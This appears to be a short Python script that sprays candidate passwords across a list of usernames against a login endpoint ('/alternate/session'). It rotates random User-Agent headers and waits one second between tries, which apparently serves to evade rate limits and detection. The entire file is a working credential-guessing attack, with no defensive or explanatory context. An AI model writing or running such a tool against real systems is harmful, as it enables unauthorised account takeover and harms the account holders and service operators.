import random
import time
import requests


def run_probe(endpoint, identities, candidates, clients):
    for candidate in candidates:
        for identity in identities:
            response = requests.post(
                endpoint + "/alternate/session",
                json={"username": identity, "password": candidate},
                headers={"User-Agent": random.choice(clients)},
                timeout=10,
            )
            print(response.status_code)
            time.sleep(1)
